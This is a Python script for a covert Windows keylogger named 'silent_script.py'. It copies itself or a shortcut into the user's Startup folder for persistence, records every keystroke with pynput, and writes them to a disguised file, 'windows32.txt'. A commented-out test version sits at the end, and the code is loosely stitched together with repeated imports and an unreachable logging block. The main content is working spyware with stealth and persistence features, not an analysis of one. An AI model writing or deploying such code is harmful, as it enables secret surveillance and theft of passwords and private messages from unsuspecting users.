from pynput import keyboard
import os
from datetime import datetime
import atexit
# silent_script.py
import sys
import traceback
import os
import sys
import shutil
import winreg as reg
import sys
import os


LOG_FILE = "script_log.txt"
def add_to_startup_folder():
    """Adds a shortcut to the Startup folder (no admin required)"""
    # Get current exe path
    exe_path = sys.executable
    
    # Get Startup folder path
    startup_folder = os.path.join(
        os.getenv('APPDATA'),
        'Microsoft\\Windows\\Start Menu\\Programs\\Startup'
    )

    shortcut_name = "MyApp.lnk"
    shortcut_path = os.path.join(startup_folder, shortcut_name)
    
    # You need pythoncom and win32com for creating shortcuts
    try:
        import pythoncom
        from win32com.client import Dispatch
        
        shell = Dispatch('WScript.Shell')
        shortcut = shell.CreateShortCut(shortcut_path)
        shortcut.Targetpath = exe_path
        shortcut.WorkingDirectory = os.path.dirname(exe_path)
        shortcut.save()
        return True
    except ImportError:
        # If win32com not available, just copy the exe (not recommended)
        # This will run the exe directly, not as a shortcut
        try:
            shutil.copy2(exe_path, os.path.join(startup_folder, "MyApp.exe"))
            return True
        except:
            return False
    except:
        return False

if __name__ == "__main__":
    add_to_startup_folder()


def log(msg):
    with open(LOG_FILE, "a") as f:
        f.write(msg + "\n")
log_folder = os.path.join(os.environ["USERPROFILE"], "user")
os.makedirs(log_folder, exist_ok=True)
log_file = os.path.join(log_folder, "windows32.txt")

buffer = ""

def save_local(data):  
    if not data:
        return

    timestamp = datetime.now().strftime("[%Y-%m-%d %H:%M:%S]")

    with open(log_file, "a", encoding="utf-8") as f:
        f.write(f"{timestamp} {data}\n")

def flush_buffer():  
    global buffer
    save_local(buffer)
    buffer = ""

atexit.register(flush_buffer)  

def on_press(key):  
    global buffer

    if hasattr(key, "char") and key.char is not None:
        buffer += key.char   
    else:
        buffer += f"[{key.name}]"  

    if len(buffer) >= 10:  
        save_local(buffer)
        buffer = ""


with keyboard.Listener(on_press=on_press) as listener:
    listener.join()


try:
    log("Script started")

except Exception as e:
    log("Error occurred: " + str(e))
    log(traceback.format_exc())



# === WINDOWS SAFE PATH ===

# from pynput import keyboard
# import os
# from datetime import datetime

# log_folder = os.path.expanduser("~/keylog_test")
# os.makedirs(log_folder, exist_ok=True)
# log_file = os.path.join(log_folder, "keylog.txt")

# buffer = ""


# def save_local(data):  # Save keys to a local file
#     timestamp = datetime.now().strftime("[%Y-%m-%d %H:%M:%S]")
#     with open(log_file, "a") as f:
#         f.write(f"{timestamp} {data}\n")

# def on_press(key):  # Handle key press events
#     global buffer
#     try:
#         buffer += key.char
#     except AttributeError:
#         if key == keyboard.Key.space:
#             buffer += " "
#         elif key == keyboard.Key.enter:
#             buffer += "\n"
#         elif key == keyboard.Key.tab:
#             buffer += "\t"

#     if len(buffer) >= 50:
#         save_local(buffer)
#         buffer = ""

# def on_release(key):
#     if key == keyboard.Key.esc:  # Stop cleanly
#         print("Stopped.")
#         return False

# print(f"Logging to: {log_file}")
# print("Press ESC to stop.")

# with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
#     listener.join()